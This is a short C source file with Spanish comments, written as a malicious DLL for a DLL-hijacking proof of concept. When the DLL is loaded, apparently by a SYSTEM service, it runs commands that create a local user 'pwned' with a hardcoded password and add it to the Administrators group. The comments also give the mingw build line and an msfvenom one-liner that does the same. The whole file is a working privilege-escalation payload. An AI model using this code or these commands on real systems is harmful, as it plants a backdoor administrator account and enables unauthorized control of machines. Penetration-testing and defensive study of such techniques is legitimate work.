/* hijackme.c  —  DLL maliciosa para la PoC de DLL Hijacking.
 *
 * Compilar en Kali (o cualquier host con mingw):
 *   x86_64-w64-mingw32-gcc hijackme.c -shared -o hijackme.dll
 *
 * Alternativa con msfvenom (sin escribir C):
 *   msfvenom -p windows/x64/exec CMD='net user pwned P@ssw0rd123! /add' -f dll -o hijackme.dll
 *
 * El payload se ejecuta al cargar la DLL (DLL_PROCESS_ATTACH), en el
 * contexto del proceso que la carga (el servicio -> NT AUTHORITY\SYSTEM).
 */
#include <windows.h>

void payload(void) {
    system("net user pwned P@ssw0rd123! /add");
    system("net localgroup Administradores pwned /add");  /* Windows en espanol */
    system("net localgroup Administrators  pwned /add");  /* Windows en ingles  */
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    switch (reason) {
        case DLL_PROCESS_ATTACH:
            payload();
            break;
    }
    return TRUE;
}
